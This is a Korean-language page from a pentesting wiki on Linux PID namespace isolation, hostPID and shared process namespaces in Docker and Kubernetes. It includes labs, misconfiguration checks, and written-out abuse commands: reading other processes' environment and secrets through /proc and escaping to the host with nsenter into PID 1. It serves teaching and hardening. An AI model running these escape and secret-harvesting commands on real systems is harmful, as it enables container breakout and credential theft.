# <span class="translation-source-anchor" id="pid-namespace"></span>PID 네임스페이스

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

PID 네임스페이스는 프로세스에 번호를 매기는 방식과 표시되는 프로세스를 제어합니다. 따라서 컨테이너는 실제 머신이 아니더라도 자체 PID 1을 가질 수 있습니다. 네임스페이스 내부에서 워크로드에는 로컬 프로세스 트리처럼 보이는 항목이 표시됩니다. 네임스페이스 외부에서 호스트는 실제 호스트 PID와 전체 프로세스 구성을 계속 확인할 수 있습니다.<sup>[[3]](#references)</sup>

보안 관점에서 PID 네임스페이스가 중요한 이유는 프로세스 가시성이 중요한 정보이기 때문입니다. 워크로드가 호스트 프로세스를 볼 수 있게 되면 서비스 이름, 명령줄 인수, 프로세스 인수로 전달된 비밀 정보, `/proc`를 통해 파악할 수 있는 환경 기반 상태, 네임스페이스 진입 대상이 될 수 있는 항목을 관찰할 수 있습니다. 적절한 조건에서 신호를 보내거나 ptrace를 사용하는 등 해당 프로세스를 단순히 보는 것 이상의 작업까지 할 수 있다면 문제는 훨씬 심각해집니다.

## <span class="translation-source-anchor" id="operation"></span>작동 방식

새 PID 네임스페이스는 자체적인 프로세스 번호 체계로 시작합니다. 네임스페이스 내부에서 생성된 첫 번째 프로세스는 해당 네임스페이스 관점에서 PID 1이 됩니다. 따라서 고아 자식 프로세스 처리와 신호 동작에서 init과 유사한 특별한 의미를 갖습니다. 이 때문에 컨테이너에서 init 프로세스, 좀비 프로세스 회수와 관련된 여러 특이 동작이 발생하며, 컨테이너에서 작은 init 래퍼를 사용하는 경우도 있습니다.<sup>[[3]](#references)</sup>

PID 네임스페이스는 계층 구조를 이룹니다. 상위 네임스페이스의 프로세스는 해당 상위 네임스페이스에서 할당된 PID를 사용해 하위 네임스페이스의 프로세스를 지정할 수 있지만, 하위 네임스페이스에서는 일반적인 PID 기반 시스템 호출로 상위 네임스페이스에만 속한 작업을 지정하거나 `setns()`를 사용해 상위 PID 네임스페이스로 이동할 수 없습니다. 상위 네임스페이스가 소유한 procfs를 하위 네임스페이스에 의도적으로 노출하면 상위 네임스페이스의 프로세스 뷰가 유출될 수 있습니다. 또한 `setns()`로 PID 네임스페이스에 들어가면 호출자 자체가 아니라 **이후에 생성되는 자식 프로세스**에 네임스페이스 변경 사항이 적용됩니다. 따라서 도구는 네임스페이스에 들어간 뒤 포크합니다. procfs 마운트는 이를 마운트한 프로세스의 PID 뷰를 유지합니다. 따라서 `unshare(CLONE_NEWPID)` 이후 새 procfs를 만드는 것은 단순한 외관상의 문제가 아니라 보안상 중요합니다.<sup>[[3]](#references)</sup>

중요한 보안 교훈은 프로세스가 자체 PID 트리만 보기 때문에 격리된 것처럼 보일 수 있지만, 그 격리는 의도적으로 해제될 수 있다는 점입니다. Docker에서는 `--pid=host`를 통해, Kubernetes에서는 `hostPID: true`를 통해 이를 설정합니다. 컨테이너가 호스트 PID 네임스페이스에 들어가면 워크로드에서 호스트 프로세스를 직접 볼 수 있게 되어, 이후의 여러 공격 경로가 훨씬 현실적인 위협이 됩니다.

## <span class="translation-source-anchor" id="lab"></span>실습

PID 네임스페이스를 수동으로 만들려면 다음과 같이 합니다:

```bash
sudo unshare --pid --fork --mount-proc bash
ps -ef
echo $$
```

이제 셸에는 비공개 프로세스 뷰가 표시됩니다. `--mount-proc` 플래그는 새 PID 네임스페이스에 맞는 procfs 인스턴스를 마운트하여 내부에서 일관된 프로세스 목록을 표시하므로 중요합니다.<sup>[[3]](#references)</sup>

컨테이너 동작을 비교하려면 다음과 같이 합니다:

```bash
docker run --rm debian:stable-slim ps -ef
docker run --rm --pid=host debian:stable-slim ps -ef | head
```

차이는 즉각적이고 이해하기 쉬우므로, 독자를 위한 첫 실습으로 적합합니다.

## <span class="translation-source-anchor" id="runtime-usage"></span>런타임 사용

Docker, Podman, containerd, CRI-O의 일반 컨테이너는 각각 자체 PID 네임스페이스를 사용합니다. Kubernetes 컨테이너는 일반적으로 서로 분리된 PID 뷰를 갖습니다. `shareProcessNamespace: true`를 설정하면 의도적으로 Pod 전체가 공유하는 뷰를 만듭니다.<sup>[[4]](#references)</sup> 반면 `hostPID: true`는 노드의 PID 네임스페이스를 선택합니다. LXC/Incus 환경도 동일한 커널 기본 요소에 의존하지만, 시스템 컨테이너 사용 사례에서는 프로세스 트리가 더 복잡해질 수 있으며 디버깅 과정에서 지름길을 택하도록 부추길 수 있습니다.

어디서나 동일한 원칙이 적용됩니다. 런타임이 PID 네임스페이스를 격리하지 않기로 했다면, 이는 컨테이너 경계를 의도적으로 약화한 것입니다.

## <span class="translation-source-anchor" id="misconfigurations"></span>잘못된 구성

대표적인 잘못된 설정은 호스트 PID 공유입니다. 팀에서는 디버깅, 모니터링 또는 서비스 관리의 편의를 이유로 이를 정당화하는 경우가 많지만, 항상 중대한 보안 예외로 취급해야 합니다. 컨테이너에 호스트 프로세스에 대한 직접적인 쓰기 권한이 없더라도, 프로세스를 볼 수 있다는 사실만으로 시스템에 관한 많은 정보를 알아낼 수 있습니다. `CAP_SYS_PTRACE`와 같은 기능이나 유용한 procfs 접근 권한이 추가되면 위험은 크게 커집니다.

또 다른 실수는 기본적으로 워크로드가 호스트 프로세스를 종료하거나 ptrace할 수 없으므로 호스트 PID 공유가 무해하다고 가정하는 것입니다. 이는 정보 열거의 가치, 네임스페이스 진입 대상의 가용성, PID 가시성이 다른 약화된 제어와 결합되는 방식을 간과한 결론입니다.

### <span class="translation-source-anchor" id="kubernetes-pod-wide-process-sharing"></span>Kubernetes Pod 전체의 프로세스 공유

`shareProcessNamespace: true`는 `hostPID`와 다릅니다. 노드의 프로세스가 아니라 **같은 Pod에 있는 다른 컨테이너의 프로세스**를 노출합니다. 침해된 사이드카나 디버그 컨테이너는 procfs 접근 검사 결과에 따라 형제 컨테이너의 명령줄과 환경 데이터를 열거하고, 자격 증명이 허용하는 경우 신호를 보내며, `/proc/<pid>/root`를 통해 형제 컨테이너의 파일 시스템을 탐색할 수 있습니다. Kubernetes는 이 경우 명령줄/환경 변수의 비밀 정보와 컨테이너 파일 시스템이 해당 Unix 권한에 의해서만 보호된다고 명시적으로 경고합니다.<sup>[[4]](#references)</sup>

클러스터 측에서 유용한 점검:

```bash
kubectl get pods -A -o json | jq -r '
  .items[] |
  select(.spec.hostPID == true or .spec.shareProcessNamespace == true) |
  [.metadata.namespace,.metadata.name,
   (.spec.hostPID // false),(.spec.shareProcessNamespace // false)] | @tsv'
```

Pod 전체의 PID 네임스페이스에 있는 침해된 컨테이너에서는 가시성이 곧 읽기 권한을 뜻한다고 가정하지 말고, 먼저 실제 접근을 확인하세요.<sup>[[4]](#references)</sup>

```bash
victim=$(ps -eo pid,args | awk '/[n]ginx|[j]ava|[p]ython/{print $1; exit}')
[ -n "$victim" ] || { echo "No candidate process found"; exit 1; }
tr '\0' ' ' < "/proc/$victim/cmdline" 2>/dev/null; echo
tr '\0' '\n' < "/proc/$victim/environ" 2>/dev/null | sed -n '1,20p'
find "/proc/$victim/root/run/secrets" -maxdepth 2 -type f -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="targeted-ephemeral-containers-in-an-existing-kubernetes-pod"></span>기존 Kubernetes Pod에 추가하는 대상 지정 임시 컨테이너

`pods/ephemeralcontainers`를 수정할 권한이 있는 Kubernetes ID는 `shareProcessNamespace`가 설정되지 않은 경우에도 실행 중인 Pod에 디버거를 추가할 수 있습니다. `--target`을 지정하면 런타임이 네임스페이스 대상 지정을 지원하는 경우 디버거가 지정된 컨테이너의 프로세스 네임스페이스에 합류합니다. 이렇게 하면 해당 컨테이너의 프로세스 뷰가 제공되며, 노드의 호스트 PID 네임스페이스에 접근하는 것은 아닙니다.<sup>[[5]](#references)</sup>

API는 별도의 하위 리소스를 사용하므로, 일반 Pod 쓰기 권한으로 해당 권한까지 있다고 가정하지 말고 `patch`/`update` 권한을 확인하세요.<sup>[[6]](#references)</sup>

권한이 있는 네임스페이스의 Pod와 컨테이너에서 대상 지정 뷰를 테스트하세요.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
ns=default; pod=myapp; container=app
kubectl auth can-i get pods -n "$ns"
kubectl auth can-i patch pods/ephemeralcontainers -n "$ns"
kubectl auth can-i update pods/ephemeralcontainers -n "$ns"
kubectl auth can-i create pods/attach -n "$ns"
kubectl -n "$ns" debug -it "pod/$pod" --image=busybox:1.36 --target="$container" -- sh
# In the debug shell: verify the target processes are actually visible.
ps -ef
```

런타임이 대상 지정을 구현하지 않았다면 디버거가 시작되지 않거나 격리된 PID 네임스페이스에 남을 수 있습니다.<sup>[[5]](#references)</sup> 대상 지정이 작동하면 [Kubernetes Pod 전체의 프로세스 공유](#kubernetes-pod-wide-process-sharing) 항목의 검사 방법을 사용해 `/proc/<pid>` 접근을 테스트하세요. 가시성이 있다고 해서 대상의 비밀을 읽거나 대상에 신호를 보낼 권한이 있는 것은 아닙니다: Unix 자격 증명 및 procfs 접근 검사도 계속 적용됩니다.<sup>[[4]](#references)[[8]](#references)</sup> Pod Security Standards는 임시 컨테이너의 권한 설정도 제한합니다.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="abuse"></span>악용

호스트 PID 네임스페이스를 공유하면 공격자는 호스트 프로세스를 조사하고, 프로세스 인수를 수집하고, 관심 있는 서비스를 식별하고, `nsenter`에 사용할 후보 PID를 찾거나, 프로세스 가시성을 ptrace 관련 권한과 결합해 호스트 또는 인접 워크로드를 방해할 수 있습니다. 경우에 따라 적절한 장기 실행 프로세스를 발견하는 것만으로도 나머지 공격 계획을 재구성하기에 충분합니다.

실질적인 첫 단계는 언제나 호스트 프로세스가 실제로 보이는지 확인하는 것입니다:

```bash
readlink /proc/self/ns/pid
ps -ef | head -n 50
ls /proc | grep '^[0-9]' | head -n 20
```

호스트 PID가 보이면 프로세스 인수와 네임스페이스 진입 대상이 가장 유용한 정보원이 되는 경우가 많습니다:

```bash
for p in 1 $(pgrep -n systemd 2>/dev/null) $(pgrep -n dockerd 2>/dev/null); do
  echo "PID=$p"
  tr '\0' ' ' < /proc/$p/cmdline 2>/dev/null; echo
done
```

`nsenter`를 사용할 수 있고 권한이 충분하다면, 보이는 호스트 프로세스를 네임스페이스 브리지로 사용할 수 있는지 테스트합니다:

```bash
which nsenter
nsenter -t 1 -m -u -n -i -p sh 2>/dev/null || echo "nsenter blocked"
```

진입이 차단되더라도 호스트 PID 공유는 서비스 구성, 런타임 구성 요소, 다음 표적으로 삼을 후보 권한 프로세스를 드러내므로 이미 유용합니다. PID 가시성만으로는 신호 전송, 추적, 민감한 `/proc/<pid>` 항목 읽기 또는 대상의 다른 네임스페이스에 참여할 권한이 **부여되지 않습니다** . 자격 증명, 덤프 가능 여부, 대상 네임스페이스를 소유한 사용자 네임스페이스의 기능, Yama/LSM 정책 및 seccomp도 여전히 중요합니다.<sup>[[3]](#references)</sup> 프로세스 인젝션 예시는 [CAP_SYS_PTRACE](../../../../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)를 참조하세요.

호스트 PID 가시성은 파일 디스크립터 악용도 더욱 현실적으로 만듭니다. 공격자는 ptrace 방식의 검사와 소유권 등에 따라 `/proc/<pid>/fd/`를 살펴보고 그 아래의 객체에 접근할 수 있습니다, procfs 마운트 옵션, 객체 유형 및 대상 서비스 모델에 따라 FD 심볼릭 링크가 보인다고 해서 열 수 있다는 뜻은 아니며, 소켓은 해당 `/proc/<pid>/fd/N` 심볼릭 링크를 여는 것만으로 복제할 수 없습니다. 별도의 `pidfd_getfd()` 원시 기능과 해당 권한 검사에 대해서는 [Linux ptrace 종료 경쟁 상태를 이용한 pidfd FD 탈취](../../../../main-system-information/kernel-lpe-cves/linux-ptrace-exit-race-pidfd_getfd-fd-theft.md)를 참조하세요.<sup>[[3]](#references)</sup>

```bash
for fd_dir in /proc/[0-9]*/fd; do
  ls -l "$fd_dir" 2>/dev/null | sed "s|^|$fd_dir -> |"
done
grep " /proc " /proc/mounts
```

이 명령은 `hidepid=1` 또는 `hidepid=2`가 프로세스 간 가시성을 줄이는지, 그리고 열린 비밀 파일, 로그 또는 Unix 소켓 같은 명백히 중요한 디스크립터가 실제로 보이는지 확인하는 데 유용합니다.

### <span class="translation-source-anchor" id="full-example-host-pid--nsenter"></span>전체 예시: 호스트 PID + `nsenter`

호스트 PID 공유는 프로세스가 호스트 네임스페이스에 참여하고 호스트 프로세스의 루트를 채택하는 데 필요한 기능을 갖춘 경우 호스트 탈출로 이어질 수 있습니다. 후자를 위해 `nsenter --root`(`-r`)가 필요합니다: 마운트 네임스페이스만 변경해도 호출자의 루트 디렉터리는 바뀌지 않습니다.<sup>[[9]](#references)</sup> `/proc/1/root`에 접근할 때는 ptrace 읽기 검사가 적용되며, 루트를 변경하려면 호출자의 사용자 네임스페이스에서 `CAP_SYS_CHROOT`가 필요합니다.<sup>[[8]](#references)[[10]](#references)</sup>

```bash
ps -ef | head -n 50
capsh --print | grep -E 'cap_sys_admin|cap_sys_chroot'
nsenter -t 1 -m -u -n -i -p -r -W / -- /bin/sh
```

명령이 성공하면 새 셸은 호스트의 마운트, UTS, 네트워크, IPC 및 PID 네임스페이스와 PID 1의 루트 파일 시스템을 사용합니다. PID 가시성만으로 호스트 권한을 얻었다고 가정하지 말고 유효 ID와 접근 권한을 확인하세요.<sup>[[9]](#references)</sup>

`nsenter` 자체가 없어도 호스트 파일 시스템이 마운트되어 있다면 호스트 바이너리를 통해 같은 결과를 얻을 수 있습니다:

```bash
/host/usr/bin/nsenter -t 1 -m -u -n -i -p -r -W / -- /bin/sh 2>/dev/null
```

### <span class="translation-source-anchor" id="recent-runtime-notes"></span>최근 런타임 참고 사항

일부 PID 네임스페이스 관련 공격은 전통적인 `hostPID: true` 설정 오류가 아니라, 컨테이너 설정 중 procfs 보호가 적용되는 방식과 관련된 런타임 구현 버그입니다.

#### <span class="translation-source-anchor" id="maskedpaths-race-to-host-procfs"></span>`maskedPaths` 경쟁 조건으로 호스트 procfs 노출

취약한 `runc` 버전에서는 컨테이너 이미지를 제어하거나 `runc exec` 작업을 실행할 수 있는 공격자가 컨테이너 내부의 `/dev/null`을 `/proc/sys/kernel/core_pattern` 같은 민감한 procfs 경로를 가리키는 심볼릭 링크로 바꿔 마스킹 단계를 경쟁 조건에 빠뜨릴 수 있었습니다. 경쟁 조건이 성공하면 마스킹 경로의 바인드 마운트가 잘못된 대상에 적용되어 새 컨테이너에서 호스트 전역 procfs 설정에 접근할 수 있습니다.<sup>[[1]](#references)</sup>

유용한 검토 명령:

```bash
jq '.linux.maskedPaths' config.json 2>/dev/null
```

이는 궁극적인 영향이 직접적인 procfs 노출과 같을 수 있기 때문에 중요합니다. 쓰기 가능한 `core_pattern` 또는 `sysrq-trigger`를 통해 호스트에서 코드를 실행하거나 서비스 거부를 일으킬 수 있습니다. 전반적인 procfs 공격 표면은 여기서 중복 설명하지 않고 전용 [마스킹된 경로](../masked-paths.md) 및 [민감한 호스트 마운트](../../sensitive-host-mounts.md) 페이지에서 다룹니다.

#### <span class="translation-source-anchor" id="namespace-injection-with-insject"></span>`insject`를 이용한 네임스페이스 주입

`insject`와 같은 네임스페이스 주입 도구는 프로세스를 생성하기 전에 대상 네임스페이스에 미리 진입하지 않아도 PID 네임스페이스와 상호작용할 수 있음을 보여 줍니다. 헬퍼가 나중에 연결하고 `setns()`를 사용한 뒤, 대상 PID 공간을 계속 볼 수 있는 상태로 실행할 수 있습니다.<sup>[[2]](#references)</sup>

```bash
sudo insject -S -p $(pidof containerd-shim) -- bash -lc 'readlink /proc/self/ns/pid && ps -ef'
```

이 기법은 주로 런타임이 이미 작업을 초기화한 뒤 네임스페이스 컨텍스트에 합류해야 하는 고급 디버깅, 공격 도구, 침해 후 작업 흐름에서 중요합니다.

### <span class="translation-source-anchor" id="related-fd-abuse-patterns"></span>관련 FD 악용 패턴

호스트 PID가 표시되는 경우 명시적으로 짚고 넘어갈 만한 패턴이 두 가지 있습니다. 첫째, 권한이 있는 프로세스가 `O_CLOEXEC`로 표시되지 않은 민감한 파일 디스크립터를 `execve()` 이후에도 열어 둔 채 유지할 수 있습니다. 둘째, 서비스가 Unix 소켓을 통해 `SCM_RIGHTS`로 파일 디스크립터를 전달할 수 있습니다. 두 경우 모두 중요한 것은 더 이상 경로명이 아니라, 권한이 낮은 프로세스가 상속하거나 전달받을 수 있는 이미 열린 핸들입니다.

컨테이너 작업에서 이는 중요한데, 경로 자체가 컨테이너 파일 시스템에서 직접 접근할 수 없더라도 해당 핸들이 `docker.sock`, 권한이 있는 로그, 호스트의 비밀 파일 또는 그 밖의 중요한 객체를 가리킬 수 있기 때문입니다.

## <span class="translation-source-anchor" id="checks"></span>점검

이 명령들의 목적은 프로세스가 비공개 PID 뷰를 갖는지, 아니면 이미 훨씬 광범위한 프로세스 목록을 열거할 수 있는지를 확인하는 것입니다.

```bash
readlink /proc/self/ns/{pid,pid_for_children,user,mnt}
grep -E '^(Name|Pid|PPid|NSpid|Uid|Gid|TracerPid):' /proc/self/status
ps -ef | head
findmnt -no TARGET,FSTYPE,OPTIONS /proc
cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null
capsh --print 2>/dev/null | grep -E 'Current:|Bounding'
```

여기서 주목할 점:<sup>[[3]](#references)</sup>

- 프로세스 목록에 명백한 호스트 서비스가 포함되어 있다면 호스트 PID 공유가 이미 적용되고 있을 가능성이 높습니다.
- 컨테이너 내부의 작은 프로세스 트리만 보이는 것이 일반적인 기준 상태입니다. `systemd`, `dockerd` 또는 관련 없는 데몬이 보이는 것은 그렇지 않습니다.
- `NSpid`는 중첩된 네임스페이스 간 PID 매핑을 드러낼 수 있습니다. 가장 왼쪽 값은 procfs 마운트와 연결된 PID 네임스페이스 기준이며, 그 뒤로 중첩 수준이 차례로 더 깊어지는 네임스페이스의 값이 이어집니다.
- `readlink /proc/self/ns/pid`만으로는 `hostPID` 여부를 입증할 수 없습니다. 격리된 컨테이너에도 유효한 PID 네임스페이스 inode가 있기 때문입니다. 프로세스 목록, procfs 마운트, 런타임 설정, 그리고 확인할 수 있는 경우 호스트 측 네임스페이스 inode를 함께 대조하세요.
- 호스트 PID가 표시되면 읽기 전용 프로세스 정보도 유용한 정찰 자료가 됩니다.

호스트 PID 공유를 사용해 실행 중인 컨테이너를 발견했다면, 이를 겉보기만 다른 설정으로 취급하지 마세요. 이는 워크로드가 관찰하고 잠재적으로 영향을 미칠 수 있는 범위를 크게 바꿉니다.





## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [runc 보안 권고: 마운트 경쟁 조건으로 인한 "masked path" 악용을 통한 컨테이너 탈출(CVE-2025-31133)](https://github.com/opencontainers/runc/security/advisories/GHSA-9493-h29p-rfm2)
- [2] [도구 릴리스 – insject: Linux 네임스페이스 인젝터](https://www.nccgroup.com/research-blog/tool-release-insject-a-linux-namespace-injector/)
- [3] [Linux man-pages 6.19 책](https://www.kernel.org/pub/linux/docs/man-pages/book/man-pages-6.19.pdf)
- [4] [Pod의 컨테이너 간 프로세스 네임스페이스 공유](https://kubernetes.io/docs/tasks/configure-pod-container/share-process-namespace/)
- [5] [실행 중인 Pod 디버그](https://kubernetes.io/docs/tasks/debug/debug-application/debug-running-pod/)
- [6] [임시 컨테이너 KEP](https://www.kubernetes.dev/resources/keps/277/)
- [7] [Pod 보안 표준](https://kubernetes.io/docs/concepts/security/pod-security-standards/)
- [8] [proc_pid_root(5)](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [9] [nsenter(1)](https://man7.org/linux/man-pages/man1/nsenter.1.html)
- [10] [chroot(2)](https://man7.org/linux/man-pages/man2/chroot.2.html)
{{#include ../../../../../banners/hacktricks-training.md}}
